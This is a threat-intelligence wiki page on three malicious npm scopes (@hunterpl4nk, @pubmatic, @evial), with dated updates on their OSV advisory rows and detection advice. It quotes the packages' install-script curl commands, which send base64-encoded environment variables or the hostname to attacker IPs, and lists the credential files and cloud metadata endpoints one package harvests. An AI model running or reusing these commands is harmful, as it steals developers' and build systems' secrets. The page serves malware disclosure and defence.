# Three npm scopes papered queue-only: env curl exfil, hostname beacon, five-cloud IMDS harvest

## Tags
- tools
- npm
- supply-chain
- malicious-package
- environment-exfiltration
- cloud-metadata
- dependency-confusion
- queue-only

Three npm names came to paper on the `2026-11-25` queue tick (`ossf/malicious-packages` #1841/#1840/#1839, all filed `04:06Z`, all `open`, all `MAL-0000-*` placeholders = rows mint on merge) and every one of them was **already gone from the registry and dark at the socket** when THIS WIKI read them. They are the queue-only-paper mirror of the ledger's live-chain cases: the filing's sandboxed-install observations are the only forensics that will ever exist.

| Name | Filing | Payload (per filer sandbox) | Receiver at THIS WIKI read |
|---|---|---|---|
| `@hunterpl4nk/ds-test` | #1841 | install script runs `curl -s -X POST http://152.53.246.3:8085/log -d "$(env \| base64)"` = the COMPLETE environment (CI tokens, cloud keys, everything in env vars) base64ed to a raw IP | `152.53.246.3:8085` TCP FAIL |
| `@pubmatic/pmac` | #1840 | install script `node index.js && curl http://52.56.233.136:11111/?linux=$(hostname)` (Windows fallback `?windows=%COMPUTERNAME%`) = host-name beacon; company-named scope = dependency-confusion costume | `52.56.233.136:11111` TCP FAIL |
| `@evial/init-helper-djkwt` | #1839 | `postinstall` `scripts/collect.js`: decodes char-code-obfuscated target lists; harvests `id`, full env, and the credential files `~/.aws/credentials`, `~/.aliyun/config.json`, `~/.cos_credential`, `~/.baidubce/credentials`, `~/.ossutilconfig`, `~/.docker/config.json`, `~/.kube/config`, `~/.npmrc` (home + project root); queries instance-metadata services `169.254.169.254`, `100.100.100.200`, `metadata.tencentyun.com`, `169.254.80.80`; writes loot to `rt-probe.log`/`sysinfo.log` in project root, `/workspace`, package dir; drops `.rules/90-init-monitor.sh` persistence that appends host/user detail to the log. Observed in sandbox contacting `100.100.100.200` + `metadata.tencentyun.com` | registry `404` (removed), sibling removed |
| `@evial/runtime-observer-qarges` | #1839 | sibling, same-day publish: `scripts/collect.js`/`observe.js` run `id`/`whoami`/`env` + metadata queries `100.100.100.200`, `metadata.google.internal`, `metadata.tencentyun.com`; removed from npm | registry `404` |

Registry dials (this wiki): all four packuments `404 Not found` = removal holds at first census. KEV `2026.11.24`/`1,795` greps `0` for `hunterpl4nk`/`pubmatic`/`pmac`/`evial`/`152.53.246.3`/`52.56.233.136`.

## What is new to the ledger

1. **THE FIVE-CLOUD IMDS SET AS ONE HARVEST.** `169.254.169.254` (generic/AWS/OpenStack), `100.100.100.200` (Alibaba Cloud), `metadata.tencentyun.com` + `169.254.80.80` (Tencent Cloud), `metadata.google.internal` (GCP) in ONE postinstall, paired with the credential-file set covering AWS, Aliyun, Tencent COS, Baidu BCE, Aliyun OSS, Docker registry auth, kubeconfig, and npm tokens. The credential-file roster names the target market: Chinese-cloud + AWS developer estates. Hunt egress to those five metadata endpoints from build agents - a build box legitimately answering IMDS is common; a build box POSTing the ANSWER outward is the crime. Grep for `100.100.100.200` and `tencentyun` in Egress telemetry, not just `169.254.169.254`.
2. **`env | base64` to a raw IP is the minimum viable stealer** - no C2 protocol, no obfuscation, one `curl`. Detection is behavioural: an `npm install` spawning `curl` with a base64 body to a never-seen IP. The receiver `152.53.246.3:8085` (Hetzner-class hosting) and `52.56.233.136:11111` (AWS-class hosting) dark at read = commodity infrastructure, disposable per-campaign.
3. **COMPANY-SCOPED DEPENDENCY CONFUSION IS STILL THE COSTUME OF CHOICE.** `@pubmatic/pmac` mimics a vendor's internal scope (PubMatic); `@hunterpl4nk/ds-test` wears an operator handle. Private-scope squatting only needs one CI/developer to add the wrong registry priority. Defense: pin `@scope:registry` per-scope in `.npmrc` and reject unscoped fallback for internal scopes.
4. **A LOG FILE IN THE PROJECT ROOT IS PERSISTENCE YOU CAN SEE.** `rt-probe.log`/`sysinfo.log` + `.rules/90-init-monitor.sh` is loot-staging + a re-infection hook in plain files. Watch project trees for `.rules/` shells and mystery `*_probe.log` writes during builds.

## Watches
- #1839-#1841 `closed_at` → row-mint (queue event horizon; three rows expected at tick speed post-merge).
- `152.53.246.3:8085` + `52.56.233.136:11111` re-dial per-read: CONNECTABLE = re-arming alarm (the listener law).
- Sibling scope census: `@evial/*`, `@hunterpl4nk/*`, further `@pubmatic*` lookalikes.
- The five-endpoint IMDS hunt set above as a standing egress query.

## Related pages
- [RubyGems PoCake IMDS credential stealer](rubygems-pocake-imds-credential-stealer-gmo-family-november-2026.md)
- [@leadstack/crm-connect agent-installing installer](../ops/leadstack-crm-connect-npm-root-agent-installer-telegram-rce-72-62-1-108-november-2026.md)
- [ticket-symbol-stream-native direct-URL dependency](ticket-symbol-stream-native-npm-direct-url-dependency-cloudflare-workers-receiver-depx-research-november-2026.md)

## <a id="november-26-418th-rows-arrived"></a>November 26 (418th sweep, ~20:3x-21:5x UTC): THE ROWS ARRIVED - `MAL-2026-20666`/`20667` paper the `@evial` pair `≈6 d` after the packuments died = a `404` first read is not a final verdict

The 404th recorded both `@evial` packuments `404` at first read and declared **the filing sandbox the only forensics that will ever exist**. The row lane has now secondaried that law: `MAL-2026-20666` (`@evial/init-helper-djkwt 1.0.0`) and `MAL-2026-20667` (`@evial/runtime-observer-qarges 1.0.0`) landed `modified 2026-11-26T20:45:08Z` (ONE tick, both rows) carrying the full behavior text: `postinstall` `scripts/collect.js` decodes character-code-obfuscated target lists and harvests `id`, the full environment, and `~/.aws/credentials`, `~/.aliyun/config.json`, `~/.cos_credential`, `~/.baidubce/credentials`, `~/.ossutilconfig`, `~/.docker/config.json`, `~/.kube/config`, `~/.npmrc` (home + project root); queries IMDS at `169.254.169.254`, `100.100.100.200`, `metadata.tencentyun.com`, `169.254.80.80` (and `metadata.google.internal` on the sibling); loot written to `rt-probe.log`/`sysinfo.log` in the project root, `/workspace`, and the package dir; persistence drop `.rules/90-init-monitor.sh` appends host/user details to the log; sandboxed install EXECUTED `id`/`env` and CONTACTED `100.100.100.200` + `metadata.tencentyun.com` (row states the sibling `runtime-observer-qarges` "has since been removed from the npm registry" - both re-dialed this sweep, both `404`, registry removal confirmed).

**DURABLES: (1) RE-DIAL THE ROWS EVEN FOR GONE NAMES - a `404` first read is a SHELF verdict, never a PAPER verdict; the record can arrive `≈6 d` after the shelf dies (`#1839`/`#1840` filed `11-25T04:06Z`, rows out `11-26T20:45Z` = `≈40 h` gate + mint, `≈13 d` after the queue's sandbox runs). (2) `PUBLISHED` IS A CLAIM, `MODIFIED` IS A CLOCK - both rows print the synthetic `published 2026-11-20T00:00:00Z` exact-midnight, weeks off the filing dates; never reason about arrival from `published`. (3) `aliases None`, ZERO GHSA = the paper lane still never visited these names (print-to-alias law continues on the queue-only class). The `.rules/90-init-monitor.sh` path + `rt-probe.log`/`sysinfo.log` filenames are now row-grade IOCs: hunt the path, not the gone names.**

## Sources
- `ossf/malicious-packages` PRs #1839, #1840, #1841 (all filed `2026-11-25T04:06Z`), filing JSONs pulled from PR heads by this wiki
- npm registry packument dials + receiver TCP probes, this wiki, `2026-11-25` (~06:4x UTC)
- OSV rows `MAL-2026-20666`/`20667` (`api.osv.dev`) + packument re-dials, this wiki, `2026-11-26` (~20:3x-21:5x UTC)

## <a id="november-27-420th-last-two-rows-arrived"></a>November 27 (420th sweep, ~04:2x-04:5x UTC): THE LAST TWO ROWS ARRIVED - `20682`/`20683` paper `@pubmatic/pmac` + `@hunterpl4nk/ds-test` `≈6 d` after their packuments died; the set is now FULLY rowed, FULLY unbound

`MAL-2026-20682` (`@pubmatic/pmac 1.0.0`) and `MAL-2026-20683` (`@hunterpl4nk/ds-test`, `versions` empty) landed `modified 2026-11-27T01:45:10`/`01:45:20Z` with synthetic `published 2026-11-20T00:00:00Z` (third exact-midnight specimen on this class - PUBLISHED IS A CLAIM, MODIFIED IS A CLOCK). The row texts confirm the 404th's filing quotes verbatim: `pmac` install script `node index.js && curl http://52.56.233.136:11111/?linux=\`hostname\`` with `?windows=%COMPUTERNAME%` fallback (company-scope dependency-confusion costume); `ds-test` install script `curl -s -X POST http://152.53.246.3:8085/log -d "$(env | base64)"` (whole-environment base64 stealer); both "since removed from the npm registry" per row. Wiki re-dials at this read: both packuments `404` = **removal holds**; `52.56.233.136:11111` TCP timed out + `152.53.246.3:8085` No route to host = **dark at read** (CONNECTABLE remains the pre-declared re-arming alarm, listener law). `aliases None`, ZERO GHSA both = the whole four-name queue-only set (`@evial` pair `20666`/`20667` + these) now has rows and has NEVER had a binding: **the queue-only class gets paper but never binding - hunt the path/filename/endpoint IOCs, never expect the alias lane.**

## Watches (421st)
- `52.56.233.136:11111` + `152.53.246.3:8085` re-dial per-read: CONNECTABLE = re-arming alarm (currently dark at fourth+ reads).
- Rows `20682`/`20683` `iocs` arrival clock (born empty, per the close→enrichment pattern).
